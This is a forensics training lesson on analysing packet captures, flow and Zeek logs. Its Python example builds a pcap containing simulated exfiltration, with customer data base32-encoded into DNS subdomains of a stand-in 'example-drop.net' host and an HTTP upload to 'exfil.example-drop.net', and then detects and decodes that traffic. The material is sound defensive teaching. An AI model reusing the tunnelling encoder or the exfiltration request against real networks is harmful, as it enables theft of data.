---
title: Network forensics
module: 4
position: 2
minutes: 45
objectives:
  - Analyse packet captures
  - Reconstruct DNS and HTTP activity
  - Use flow and proxy logs
skills: [forensic-artefact-analysis]
sources:
  - title: "Wireshark user's guide"
    url: https://www.wireshark.org/docs/wug_html_chunked/
  - title: "Zeek documentation: log files"
    url: https://docs.zeek.org/en/master/logs/index.html
  - title: "pcap file format (IETF draft)"
    url: https://www.ietf.org/archive/id/draft-ietf-opsawg-pcap-04.html
---

## Why this matters

Endpoints can be wiped and logs edited, but network traffic recorded by separate devices is hard for an attacker to change after the fact. Network evidence answers "where did the data go?", "which other machines talked to the attacker?", and "when did the communication start?". Full packet captures show the content itself; flow and proxy logs show who talked to whom, how much and when, for far longer periods.

## Sources of network evidence

| Source | Contains | Retention |
|---|---|---|
| **Full packet capture (pcap)** | Every byte, including payloads (unless encrypted) | Hours to days (large) |
| **Flow records** (NetFlow, IPFIX, VPC flow logs) | Source, destination, ports, bytes, packets, times | Weeks to months |
| **Zeek logs** | Parsed connections, DNS, HTTP, TLS (SNI, certificates), files | Weeks |
| **DNS logs** | Queries and answers | Varies |
| **Proxy / firewall / IDS logs** | URLs, allowed or blocked connections, alerts | Varies |

With most traffic encrypted (TLS), payloads are often unreadable, but metadata still tells a lot: DNS queries, the TLS server name (SNI), certificate details, JA3/JA4 fingerprints, timing and volume.

## Parsing a capture

Tools: Wireshark and `tshark` for interactive and scripted analysis, Zeek to turn pcaps into logs, NetworkMiner to extract files. The example writes a small pcap in the standard format, then parses it from raw bytes the way these tools do (Ethernet → IPv4 → UDP/TCP → DNS/HTTP), looking for data leaving the network:

```python
import struct, socket, tempfile, base64, os
from collections import defaultdict
def ip_hdr(src, dst, proto, payload_len):
    return struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + payload_len, 0, 0, 64, proto, 0, socket.inet_aton(src), socket.inet_aton(dst))
def dns_query(name, txid):
    q = b"".join(bytes([len(p)]) + p.encode() for p in name.split(".")) + b"\0" + struct.pack("!HH", 1, 1)
    return struct.pack("!HHHHHH", txid, 0x0100, 1, 0, 0, 0) + q
def frame(src, dst, proto, l4):
    return b"\0" * 12 + b"\x08\x00" + ip_hdr(src, dst, proto, len(l4)) + l4      # Ethernet (zero MACs) + IPv4
packets, t = [], 1795500000
for i, name in enumerate(["www.company.example", "outlook.office365.com", "update.example-cdn.net"]):
    p = dns_query(name, i); packets.append((t + i, frame("10.0.4.31", "10.0.0.53", 17, struct.pack("!HHHH", 50000 + i, 53, 8 + len(p), 0) + p)))
secret = b"name,email,card_last4\nAna,ana@example.com,4471\nBen,ben@example.com,9902\n" * 3
chunks = base64.b32encode(secret).decode().rstrip("=").lower()
for i in range(0, len(chunks), 50):                                           # DNS tunnelling: data hidden in subdomains
    p = dns_query(f"{chunks[i:i+50]}.t.example-drop.net", 100 + i); packets.append((t + 10 + i // 50, frame("10.0.4.31", "10.0.0.53", 17, struct.pack("!HHHH", 51000, 53, 8 + len(p), 0) + p)))
body = os.urandom(3000)
http = b"POST /upload?id=ana HTTP/1.1\r\nHost: exfil.example-drop.net\r\nUser-Agent: curl/8.5.0\r\nContent-Length: 3000\r\n\r\n" + body
packets.append((t + 40, frame("10.0.4.31", "193.42.33.9", 6, struct.pack("!HHIIBBHHH", 52000, 80, 1, 1, 0x50, 0x18, 65535, 0, 0) + http)))

path = os.path.join(tempfile.mkdtemp(), "capture.pcap")
with open(path, "wb") as f:
    f.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1))         # pcap global header, linktype Ethernet
    for ts, data in packets: f.write(struct.pack("<IIII", ts, 0, len(data), len(data)) + data)

# ---- analysis: parse the pcap from raw bytes ----
raw = open(path, "rb").read(); off = 24; dns_by_domain = defaultdict(list); http_requests = []
while off < len(raw):
    ts, _, caplen, _ = struct.unpack_from("<IIII", raw, off); pkt = raw[off + 16: off + 16 + caplen]; off += 16 + caplen
    ip = pkt[14:]; proto = ip[9]; src, dst = socket.inet_ntoa(ip[12:16]), socket.inet_ntoa(ip[16:20]); l4 = ip[20:]
    if proto == 17 and struct.unpack("!H", l4[2:4])[0] == 53:
        q, labels, i = l4[8 + 12:], [], 0
        while q[i]: labels.append(q[i + 1:i + 1 + q[i]].decode()); i += 1 + q[i]
        dns_by_domain[".".join(labels[-2:])].append(".".join(labels))
    elif proto == 6:
        payload = l4[20:]; head = payload.split(b"\r\n\r\n")[0].decode()
        http_requests.append((ts, src, dst, head.splitlines()[0], dict(l.split(": ", 1) for l in head.splitlines()[1:]), len(payload) - len(head) - 4))
print(f"{len(packets)} packets parsed")
for domain, names in dns_by_domain.items():
    longest = max(len(n.split(".")[0]) for n in names)
    print(f"DNS {domain:22} queries={len(names):<3} longest first label={longest:<3}{'  <-- possible DNS tunnelling' if longest > 40 else ''}")
for ts, src, dst, line, hdr, size in http_requests:
    print(f"HTTP {src} -> {dst} {line} Host={hdr['Host']} UA={hdr['User-Agent']} body={size} bytes")
sub = "".join(n.split(".")[0] for n in dns_by_domain["example-drop.net"]).upper()
print("decoded tunnel data:", base64.b32decode(sub + "=" * (-len(sub) % 8))[:47])
```

```text
11 packets parsed
DNS company.example        queries=1   longest first label=3  
DNS office365.com          queries=1   longest first label=7  
DNS example-cdn.net        queries=1   longest first label=6  
DNS example-drop.net       queries=7   longest first label=50   <-- possible DNS tunnelling
HTTP 10.0.4.31 -> 193.42.33.9 POST /upload?id=ana HTTP/1.1 Host=exfil.example-drop.net UA=curl/8.5.0 body=3000 bytes
decoded tunnel data: b'name,email,card_last4\nAna,ana@example.com,4471\n'
```

Normal DNS lookups have short labels; the queries to `example-drop.net` carry long, random-looking first labels, a classic sign of **DNS tunnelling**, and decoding them (base32 here) recovered the customer data being smuggled out. The HTTP POST shows a further 3,000-byte upload by `curl` to the same attacker domain. In real cases, payloads are often encrypted (TLS, or encrypted before tunnelling), so the evidence is the pattern: query volume and length, destination, timing and bytes sent.

## Flow and log analysis

When there's no pcap, flow logs still show volumes and destinations. Look for: large outbound transfers to new destinations, regular **beaconing** (connections at fixed intervals, a sign of command-and-control), connections at unusual hours, internal hosts talking to each other unexpectedly (lateral movement), and traffic to newly registered domains. Correlate IPs with DHCP logs to identify which device held an address at that time, and with proxy logs for user names.

## Common mistakes

- **Not capturing traffic early** (retention is short).
- **Ignoring metadata** because payloads are encrypted.
- **Forgetting DHCP and NAT** when attributing IPs to devices.
- **Assuming one tool's parser is right** for odd traffic; verify with another.
- **Capturing without authority** or beyond scope (privacy laws apply).

## Try it

Flow logs show a workstation connecting to the same external IP every 300 seconds (± 2 s) for 9 days, each transfer about 1 KB, plus one 2 GB upload on the last day. What does this suggest and what do you do next?

Possible answer: regular small connections at a fixed interval suggest malware **beaconing** to command-and-control; the 2 GB upload suggests exfiltration at the end. Next: identify the device and user at those times (DHCP, proxy logs), check DNS logs for the domain behind the IP and TLS SNI/certificates, capture current traffic if still active, acquire memory and disk from the workstation, block the destination (coordinating with responders), and check for other internal hosts contacting the same IP.

## Summary

- Network evidence comes from packet captures, flows, Zeek, DNS, proxy and firewall logs, each with different detail and retention.
- Parsing captures reconstructs DNS, HTTP and other activity; DNS tunnelling, beaconing and large outbound transfers are key patterns.
- With encrypted traffic, metadata (DNS, SNI, volume, timing) still carries strong evidence; attribute IPs carefully via DHCP and NAT records.

## Key terms

- **pcap:** Standard file format for packet captures.
- **Flow record:** Summary of a network conversation (who, when, how much).
- **DNS tunnelling:** Hiding data in DNS queries and responses.
- **Beaconing:** Regular check-ins from malware to its controller.
- **SNI:** The server name sent in clear during a TLS handshake.
- **Zeek:** Network monitor producing structured logs from traffic.
